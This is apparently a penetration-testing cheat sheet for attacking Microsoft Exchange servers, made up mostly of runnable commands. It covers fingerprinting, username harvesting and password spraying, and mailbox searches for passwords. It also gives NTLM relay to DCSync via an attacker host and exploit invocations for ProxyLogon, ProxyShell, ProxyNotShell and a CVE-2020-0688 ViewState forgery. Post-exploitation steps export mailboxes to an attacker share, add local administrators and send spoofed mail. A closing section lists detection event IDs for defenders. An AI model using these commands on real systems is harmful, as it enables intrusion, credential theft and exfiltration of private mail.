# Microsoft Exchange Attacks

Microsoft Exchange Server exposes public web/mail interfaces (`/owa/`, `/ecp/`, `/EWS/`, `/autodiscover/`, `/oab/`, `/mapi/`, `/rpc/`, `/powershell/`, `/Microsoft-Server-ActiveSync`) and integrates deeply with Active Directory via `Exchange Windows Permissions` and `Exchange Trusted Subsystem`. Compromising an Exchange server or a privileged Exchange role frequently leads directly to Domain Admin (`WriteDACL` -> `DCSync`).

---

## 1. Discovery & Version Fingerprinting

### Default Ports & Endpoints

| Port / Path | Service / Function |
|---|---|
| `443` / `80` | HTTPS / HTTP (`OWA`, `ECP`, `EWS`, `Autodiscover`, `OAB`, `MAPI`, `RPC`, `PowerShell`) |
| `25` / `587` | SMTP relay & authenticated submission |
| `143` / `110` / `135` / `389` | IMAP / POP3 / RPC / AD LDAP integration |

### Nmap, DNS & Endpoint Probing

```bash
# DNS & network discovery
nslookup -type=MX <DOMAIN> <DC_IP>
nslookup autodiscover.<DOMAIN>
nslookup mail.<DOMAIN>
nmap -p 443,80,25,587 --script http-title,http-headers -sV <TARGET_SUBNET>
nmap -p 25,80,110,143,443,587,993,995 --script smtp-ntlm-info,http-ntlm-info <EXCHANGE_IP>
nmap -p 443 --script http-auth-finder,http-ntlm-info --script-args http-ntlm-info.root=/owa <EXCHANGE_IP>
nmap -p 443 --script http-ntlm-info --script-args http-ntlm-info.root=/ews/exchange.asmx <EXCHANGE_IP>

# CVE checks (ProxyShell & ProxyLogon)
nmap -p 443 --script http-vuln-exchange-proxyshell <EXCHANGE_IP>
nmap -p 443 --script http-vuln-cve2021-26855 <EXCHANGE_IP>

# Endpoint probing, NTLM disclosure, and X-OWA-Version fingerprinting
curl -sk https://<EXCHANGE_IP>/owa/ -D- | grep -iE 'X-OWA-Version|X-FE|X-BE|Set-Cookie|Location'
curl -sk https://<EXCHANGE_IP>/owa/auth/logon.aspx | grep -iE 'owaVersion|version|build|exchange'
curl -sk https://<EXCHANGE_IP>/EWS/Exchange.asmx -D- | grep -iE 'ExchangeServiceVersionType|Version'
curl -sk https://<EXCHANGE_IP>/autodiscover/autodiscover.xml -D- | grep -iE 'Build|Version'
curl -sk https://<EXCHANGE_IP>/ews/exchange.asmx --ntlm -u ':' -D- 2>/dev/null | grep -i 'www-authenticate'
curl -sk https://<EXCHANGE_IP>/ecp -D-
curl -sk https://<EXCHANGE_IP>/oab/ -D-
curl -sk https://<EXCHANGE_IP>/mapi/nspi -D-

# Automated Python version check & exchecker
python3 -c "import requests, re; r = requests.get('https://<EXCHANGE_IP>/owa/auth/logon.aspx', verify=False); print(set(re.findall(r'[0-9]{2}\.[0-9]\.[0-9]{4}\.[0-9]+', r.text)))"
python3 exchecker.py -t <EXCHANGE_IP>
```

### Build Numbers -> Vulnerability Mapping

| Build Prefix | Exchange Version | Patched Baseline |
|---|---|---|
| `15.2.xxxxx` | Exchange 2019 | ProxyLogon: `15.2.721.2+` \| ProxyShell: `15.2.986.5+` \| ProxyNotShell: `15.2.1118.20+` |
| `15.1.xxxxx` | Exchange 2016 | ProxyLogon: `15.1.2308.21+` \| ProxyShell: `15.1.2375.17+` \| ProxyNotShell: `15.1.2507.17+` |
| `15.0.xxxxx` | Exchange 2013 | ProxyLogon: `15.0.1497.26+` \| ProxyShell: `15.0.1497.23+` |
| `14.3.xxxxx` | Exchange 2010 | ProxyLogon patched \| ProxyShell N/A \| `CVE-2020-0688` vulnerable |

### AD Discovery (SPNs, Configuration Partition & `PrivExchange` ACLs)

```cmd
setspn -Q "exchangeMDB/*"
setspn -Q "exchangeRFR/*"
```

```powershell
([adsisearcher]'(servicePrincipalName=exchangeMDB*)').FindAll() | ForEach-Object { $_.Properties.dnshostname }
Get-ADComputer -Filter * -Properties ServicePrincipalName | Where-Object { $_.ServicePrincipalName -like '*exchangeMDB*' }

Import-Module .\MailSniper.ps1
Invoke-DomainHarvestOWA -ExchHostname '<EXCHANGE_IP>'
Invoke-DomainHarvestAutodiscover -ExchHostname '<EXCHANGE_IP>'

Get-DomainObjectAcl -Identity 'DC=<DOMAIN>,DC=<TLD>' -ResolveGUIDs | Where-Object {
    $_.IdentityReferenceName -match 'Exchange' -and $_.ActiveDirectoryRights -match 'WriteDacl|GenericAll'
}
```

```bash
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Configuration,DC=<DOMAIN>,DC=<TLD>' '(objectClass=msExchExchangeServer)' name networkAddress serialNumber
impacket-dacledit -action read -target-dn 'DC=<DOMAIN>,DC=<TLD>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>' | grep -i 'exchange'
```

---

## 2. User Enumeration & Password Spraying (OWA / EWS / ActiveSync)

OWA timing differences (~300–700 ms slower when a username exists in AD) and Autodiscover JSON checks allow pre-lockout user discovery before spraying. ActiveSync (`/Microsoft-Server-ActiveSync`) is frequently less monitored than OWA.

```powershell
Import-Module .\MailSniper.ps1

# 1. Harvest valid usernames via OWA / EWS timing
Invoke-UsernameHarvestOWA -ExchHostname '<EXCHANGE_IP>' -Domain '<NETBIOS>' -UserList <USERS_FILE> -OutFile valid-users.txt
Invoke-UsernameHarvestEWS -ExchHostname '<EXCHANGE_IP>' -Domain '<NETBIOS>' -UserList <USERS_FILE> -OutFile valid-ews-users.txt

# 2. Password spray OWA, EWS, or ActiveSync (1 password per lockout window)
Invoke-PasswordSprayOWA -ExchHostname '<EXCHANGE_IP>' -UserList .\valid-users.txt -Password '<PASSWORD>' -Threads 5 -OutFile owa-spray.txt
Invoke-PasswordSprayEWS -ExchHostname '<EXCHANGE_IP>' -UserList .\valid-users.txt -Password '<PASSWORD>' -Threads 5 -OutFile ews-spray.txt
Invoke-PasswordSprayActiveSync -ExchHostname '<EXCHANGE_IP>' -UserList .\valid-users.txt -Password '<PASSWORD>' -Threads 5
```

```bash
# Autodiscover user existence probe (200 = valid, 302/404 = invalid)
curl -sk "https://<EXCHANGE_IP>/autodiscover/autodiscover.json?Email=<USERNAME>@<DOMAIN>&Protocol=Autodiscoverv1"

# Spray from Linux via Ruler or SprayingToolkit (atomizer.py)
ruler --domain '<DOMAIN>' --insecure brute --users <USERS_FILE> --passwords <PASSWORDS_FILE> --delay 0 --verbose
python3 atomizer.py owa '<EXCHANGE_IP>' '<PASSWORD>' <USERS_FILE> --threads 3
python3 atomizer.py ews '<EXCHANGE_IP>' '<PASSWORD>' <USERS_FILE>

# Manual OWA form post check (302 Location: /owa/ = valid)
curl -sk "https://<EXCHANGE_IP>/owa/auth.owa" -c cookies.txt -b cookies.txt -X POST \
  -d 'destination=https://<EXCHANGE_IP>/owa/&flags=4&forcedownlevel=0&username=<NETBIOS>%5C<USERNAME>&password=<PASSWORD>&isUtf8=1' -D- | head -20
```

---

## 3. GAL, OAB & Mailbox Hunting (EWS / MAPI / `ApplicationImpersonation`)

### Global Address List (GAL) & Offline Address Book (OAB)

```powershell
Import-Module .\MailSniper.ps1
Get-GlobalAddressList -ExchHostname '<EXCHANGE_IP>' -Username '<NETBIOS>\<USERNAME>' -Password '<PASSWORD>' -OutFile gal_emails.txt
Get-ADUsernameFromEWS -ExchHostname '<EXCHANGE_IP>' -Username '<NETBIOS>\<USERNAME>' -Password '<PASSWORD>' -EmailList .\gal_emails.txt -OutFile gal_usernames.txt
```

```bash
# Impacket-based exchanger.py (NSPI) & Ruler (MAPI)
python3 exchanger.py '<NETBIOS>/<USERNAME>:<PASSWORD>@<EXCHANGE_IP>' nspi list-tables
python3 exchanger.py '<NETBIOS>/<USERNAME>:<PASSWORD>@<EXCHANGE_IP>' nspi dump-tables -guid <GUID>
ruler --domain '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --email '<USERNAME>@<DOMAIN>' --insecure abk dump --output gal.txt

# OWA GetPeopleFilters / FindPeople API (after auth to owa_cookies.txt)
curl -sk "https://<EXCHANGE_IP>/owa/service.svc?action=GetPeopleFilters" -c owa_cookies.txt -b owa_cookies.txt \
  -H 'Content-Type: application/json; charset=UTF-8' \
  -d '{"__type":"GetPeopleFiltersRequest:#Exchange","Header":{"__type":"JsonRequestHeaders:#Exchange","RequestServerVersion":"Exchange2013","TimeZoneContext":{"__type":"TimeZoneContext:#Exchange","TimeZoneDefinition":{"__type":"TimeZoneDefinitionType:#Exchange","Id":"UTC"}}}}'

# Offline Address Book (OAB) — unauthenticated /oab/ check & parser
curl -sk "https://<EXCHANGE_IP>/oab/oab.xml" -D-
curl -sk "https://<EXCHANGE_IP>/oab/<OAB_GUID>/udetails.oab" -o udetails.oab
python3 oabparser.py udetails.oab > users.txt
```

### EWS Mailbox Search, Open Inboxes & `ApplicationImpersonation`

```powershell
# Current mailbox, shared/open inboxes, and enterprise search (with ApplicationImpersonation)
Invoke-SelfSearch -Mailbox '<USERNAME>@<DOMAIN>' -ExchHostname '<EXCHANGE_IP>' -Terms 'password','creds','credentials','vpn','secret','token' -OutputCsv mailbox_search.csv
Invoke-SelfSearch -Mailbox '<USERNAME>@<DOMAIN>' -ExchHostname '<EXCHANGE_IP>' -Terms 'password' -Folder 'Sent Items'
Invoke-OpenInboxFinder -EmailList .\gal_emails.txt -ExchHostname '<EXCHANGE_IP>' -Username '<NETBIOS>\<USERNAME>' -Password '<PASSWORD>'
Invoke-GlobalMailSearch -ImpersonationAccount '<TARGET_USER>@<DOMAIN>' -ExchHostname '<EXCHANGE_IP>' -Terms 'password','secret','vpn' -OutputCsv all_mailboxes.csv

# Check or assign ApplicationImpersonation / Mailbox Import Export (Exchange Management Shell)
Get-ManagementRoleAssignment -Role ApplicationImpersonation -GetEffectiveUsers
New-ManagementRoleAssignment -Name 'ImpersonationRole' -Role 'ApplicationImpersonation' -User '<USERNAME>@<DOMAIN>'
New-ManagementRoleAssignment -Role 'Mailbox Import Export' -User '<USERNAME>'
```

```bash
# ewsManage.py CLI or Python exchangelib (DELEGATE / IMPERSONATION)
python3 ewsManage.py --email '<USERNAME>@<DOMAIN>' --password '<PASSWORD>' -H '<EXCHANGE_IP>' -f inbox
```

```python
# exchangelib EWS inbox reader (use access_type=DELEGATE for own mailbox, IMPERSONATION when role is held)
from exchangelib import Credentials, Account, Configuration, DELEGATE, IMPERSONATION
from exchangelib.protocol import BaseProtocol, NoVerifyHTTPAdapter

BaseProtocol.HTTP_ADAPTER_CLS = NoVerifyHTTPAdapter
creds = Credentials(username='<NETBIOS>\\<USERNAME>', password='<PASSWORD>')
config = Configuration(server='<EXCHANGE_IP>', credentials=creds)
acct = Account(primary_smtp_address='<TARGET_USER>@<DOMAIN>', config=config, autodiscover=False, access_type=IMPERSONATION)
for item in acct.inbox.all().order_by('-datetime_received')[:20]:
    print(item.subject, item.author.email_address, str(item.text_body)[:200])
```

---

## 4. `PrivExchange` & Exchange NTLM Relay (`CVE-2024-21410`)

On unpatched Exchange (`2013 < CU22`, `2016 < CU12`, `2019 < CU1`), `Exchange Windows Permissions` (`EWP`) holds `WriteDACL` on the domain object, and Exchange servers belong to `Exchange Trusted Subsystem` (nested in `EWP`). Any mailbox user can call EWS PushSubscription so Exchange authenticates outbound to `ntlmrelayx` -> LDAP/SMB/EWS.

- **`CVE-2024-21410` (CVSS 9.8, Feb 2024):** Relays coerced NTLM auth to Exchange 2016/2019 when Extended Protection for Authentication (EPA) is missing (patched in `KB5035606` / CU14).

```bash
# PrivExchange -> LDAPS/LDAP WriteDACL escalation -> DCSync
sudo impacket-ntlmrelayx -t ldap://<DC_FQDN> --escalate-user '<USERNAME>' --no-smb-server --no-wcf-server
python3 privexchange.py -ah <ATTACKER_IP> -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' <EXCHANGE_IP>
impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_FQDN>' -just-dc

# Alternative targets: SMB host or Exchange EWS (CVE-2024-21410)
sudo impacket-ntlmrelayx --no-http-server -smb2support -t smb://<TARGET_IP>
sudo impacket-ntlmrelayx -t "https://<EXCHANGE_IP>/EWS/Exchange.asmx" --no-smb-server --escalate-user '<USERNAME>'
python3 PetitPotam.py <ATTACKER_IP> <HIGH_PRIV_HOST>
```

```powershell
# Check Exchange EPA configuration on Exchange Management Shell
Get-AuthConfig | Select-Object *Protection*
Get-WebServicesVirtualDirectory -Server '<EXCHANGE_HOST>' | Select-Object Name, ExtendedProtectionPolicy
```

---

## 5. High-Impact Exchange CVEs

| Vulnerability | CVE(s) | Scope / Pre-Conditions | Mechanism & Key Tooling |
|---|---|---|---|
| **ProxyLogon** | `CVE-2021-26855` + `CVE-2021-27065` | Pre-auth Exchange 2013/2016/2019 (< Mar 2021 CU) | CAS SSRF (`X-AnonResource-Backend` / `X-BEResource`) + `Set-OabVirtualDirectory` arbitrary `.aspx` write (`proxylogon.py` / MSF `exchange_proxylogon_rce`) |
| **ProxyShell** | `CVE-2021-34473` + `CVE-2021-34523` + `CVE-2021-31207` | Pre-auth Exchange 2013/2016/2019 (< May 2021 CU) | Autodiscover path-confusion SSRF + `/powershell/?X-Rps-CAT=` EoP + `New-MailboxExportRequest` PST launder (`proxyshell_check.py` / `proxyshell.py` / MSF `exchange_proxyshell_rce`) |
| **ProxyNotShell / OWASSRF** | `CVE-2022-41040` / `CVE-2022-41080` + `CVE-2022-41082` | Valid mailbox Exchange 2013/2016/2019 (< Nov 2022 CU) | Authenticated Autodiscover/OWA SSRF + PowerShell deserialization RCE (`CVE-2022-41040.py` / `owassrf.py` / MSF `exchange_proxynotshell_rce`) |
| **Static Machine Key** | `CVE-2020-0688` | Any Exchange user Exchange 2010–2019 (< Feb 2020) | Hardcoded ECP `validationKey` -> forged ASP.NET ViewState deserialization (`ysoserial.exe` / MSF `exchange_ecp_viewstate`) |

```bash
# ProxyLogon SSRF probe & exploit
curl -sk "https://<EXCHANGE_IP>/owa/auth/x.js" -H "Cookie: X-AnonResource=true; X-AnonResource-Backend=<EXCHANGE_IP>/ecp/default.flt?~3" -D- | head -5
python3 proxylogon_checker.py --host <EXCHANGE_IP>
python3 proxylogon.py <EXCHANGE_IP> '<TARGET_USER>@<DOMAIN>'

# ProxyShell SSRF probe, checker, and PoC
curl -sk "https://<EXCHANGE_IP>/autodiscover/autodiscover.json?@<EXCHANGE_IP>/autodiscover/autodiscover.json%3F" -H 'Content-Type: text/xml' -D- | head -20
python3 proxyshell_check.py -t <EXCHANGE_IP>
python3 proxyshell.py -u "https://<EXCHANGE_IP>" -e '<TARGET_USER>@<DOMAIN>'

# ProxyNotShell & OWASSRF
python3 CVE-2022-41040.py --username '<USERNAME>@<DOMAIN>' --password '<PASSWORD>' --exchange-url "https://<EXCHANGE_IP>" --command 'whoami'
python3 owassrf.py --host <EXCHANGE_IP> --user '<USERNAME>@<DOMAIN>' --password '<PASSWORD>' --command 'whoami'

# CVE-2020-0688: grab ECP canary & forge ViewState with static key CB2721ABDAF8E9DC516D621D8B8BF13A2C9E8689A25303BF
curl -sk "https://<EXCHANGE_IP>/ecp/" -c ecp_cookies.txt -X POST -d 'username=<NETBIOS>%5C<USERNAME>&password=<PASSWORD>' -D- | grep -i canary
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd.exe /c powershell -enc <BASE64_CMD>" \
  --validationalg=SHA1 --validationkey=CB2721ABDAF8E9DC516D621D8B8BF13A2C9E8689A25303BF --generator=B97B4E27 --viewstateuserkey=<CANARY> --isdebug -islegacy
curl -sk "https://<EXCHANGE_IP>/ecp/default.aspx" -c ecp_cookies.txt -X POST --data "__VIEWSTATEGENERATOR=B97B4E27&__VIEWSTATE=<MALICIOUS_VIEWSTATE>&__EVENTVALIDATION=<EVENT_VALIDATION>"
```

```text
# Metasploit Exchange modules
exploit/windows/http/exchange_proxylogon_rce
exploit/windows/http/exchange_proxyshell_rce
exploit/windows/http/exchange_proxynotshell_rce
exploit/windows/http/exchange_ecp_viewstate
```

---

## 6. Post-Exploitation, AD Privesc, Exchange PowerShell & SMTP

### Exchange AD Privesc (`WriteDACL` -> `DCSync`)

```powershell
# With Organization Management or Exchange Trusted Subsystem on AD
Add-ADGroupMember -Identity 'Exchange Windows Permissions' -Members '<USERNAME>'
Import-Module .\PowerView.ps1
Add-DomainObjectAcl -TargetIdentity 'DC=<DOMAIN>,DC=<TLD>' -PrincipalIdentity '<USERNAME>' -Rights DCSync -Verbose
```

```cypher
// BloodHound Cypher — Exchange groups and server paths to Domain / Domain Admins
MATCH p=shortestPath((g:Group {name:"EXCHANGE WINDOWS PERMISSIONS@<DOMAIN>"})-[*1..]->(d:Domain)) RETURN p
MATCH (g:Group {name:"EXCHANGE TRUSTED SUBSYSTEM@<DOMAIN>"})-[:MemberOf]->(g2:Group) RETURN g2.name
MATCH p=shortestPath((c:Computer)-[*1..]->(g:Group {name:"DOMAIN ADMINS@<DOMAIN>"})) WHERE c.name CONTAINS "EXCHANGE" RETURN p
```

### Exchange PowerShell Remoting & `New-MailboxExportRequest`

Common IIS drop paths created during post-exploitation/cleanup audits include `C:\inetpub\wwwroot\aspnet_client\`, `...\V15\FrontEnd\HttpProxy\owa\auth\`, `...\FrontEnd\HttpProxy\autodiscover\`, `...\ClientAccess\OAB\`, and `...\ClientAccess\ecp\`.

```powershell
# Connect to Exchange remote PowerShell (/PowerShell/)
$Cred = Get-Credential
$Session = New-PSSession -ConfigurationName Microsoft.Exchange -ConnectionUri "http://<EXCHANGE_HOST>/PowerShell/" -Authentication Kerberos -Credential $Cred
Import-PSSession $Session -DisableNameChecking

# Exchange PowerShell recon
Get-ExchangeServer | Select-Object Name, AdminDisplayVersion, Site, ServerRole
Get-Mailbox -ResultSize Unlimited | Select-Object DisplayName, UserPrincipalName, PrimarySmtpAddress
Get-MailboxStatistics -Server '<EXCHANGE_HOST>' | Sort-Object TotalItemSize -Descending | Select-Object DisplayName, TotalItemSize -First 20
Get-ManagementRoleAssignment -Role 'Organization Management' -GetEffectiveUsers
Get-EcpVirtualDirectory -Server '<EXCHANGE_HOST>' | Select-Object ExternalUrl, InternalUrl
Get-OwaVirtualDirectory -Server '<EXCHANGE_HOST>' | Select-Object ExternalUrl, InternalUrl
Get-OfflineAddressBook | Select-Object Name, Server

# Export mailbox to PST (data exfiltration) & cleanup export request
New-MailboxExportRequest -Mailbox '<TARGET_USER>@<DOMAIN>' -FilePath '\\<ATTACKER_IP>\share\<TARGET_USER>.pst'
Get-MailboxExportRequest | Get-MailboxExportRequestStatistics
Get-MailboxExportRequest | Remove-MailboxExportRequest

# Execute command on Exchange host from management session
Invoke-Command -ComputerName '<EXCHANGE_HOST>' -ScriptBlock { net localgroup administrators '<NETBIOS>\<USERNAME>' /add }
```

### SMTP Open Relay, Enumeration & Internal Phishing

```bash
# Test external open relay vs internal unauthenticated relay via swaks
swaks --to '<EXTERNAL_EMAIL>' --from 'admin@<DOMAIN>' --server <EXCHANGE_IP> --port 25
swaks --to '<TARGET_USER>@<DOMAIN>' --from 'ceo@<DOMAIN>' --server <EXCHANGE_IP> --port 25 --body '<MESSAGE_BODY>'
swaks --to '<TARGET_USER>@<DOMAIN>' --from '<USERNAME>@<DOMAIN>' --server <EXCHANGE_IP> --auth LOGIN --auth-user '<NETBIOS>\<USERNAME>' --auth-password '<PASSWORD>' --tls

# SMTP VRFY / RCPT user enumeration
smtp-user-enum -M VRFY -U <USERS_FILE> -t <EXCHANGE_IP> -p 25
smtp-user-enum -M RCPT -U <USERS_FILE> -t <EXCHANGE_IP> -p 25
```

---

## 7. Detection, MITRE ATT&CK & Quick Workflow

- **Key Telemetry & Event IDs:** `4625` (OWA/EWS brute-force/spray), `4103`/`4104` (PowerShell script block & `New-MailboxExportRequest`), `4728` (Exchange AD group additions), `5136` (domain object `WriteDACL` modification), Exchange audit logs (`Get-AdminAuditLog`), IIS W3SVC logs (`/autodiscover/`, `/ecp/`, `/owa/auth/` anomalous POSTs), `w3wp.exe` or `MSExchangeMailboxReplication.exe` child processes, unexpected `.aspx` files in `aspnet_client` / `owa\auth` / `autodiscover`.
- **MITRE ATT&CK:** `T1190` (Public-Facing Exploit), `T1505.003` (Web Shell), `T1114.002` (Remote Email Collection), `T1087.003` (GAL Discovery), `T1078.002` (Spray), `T1548` (`PrivExchange` Escalation), `T1534` (Internal Spearphishing).

```text
Discovered Exchange Server
├── Pre-Mar / Pre-May 2021 unpatched? ──▶ ProxyLogon (§5) / ProxyShell (§5)
├── Pre-Nov 2022 + valid mailbox?     ──▶ ProxyNotShell / OWASSRF (§5)
├── Pre-Feb 2020 + any cred?          ──▶ CVE-2020-0688 Static ViewState Key (§5)
├── No creds yet?                     ──▶ OWA/Autodiscover user enum -> OWA/ActiveSync spray (§2)
└── 1+ valid mailbox?                 ──▶ GAL/OAB dump + EWS search (§3) + PrivExchange / CVE-2024-21410 relay (§4)
```
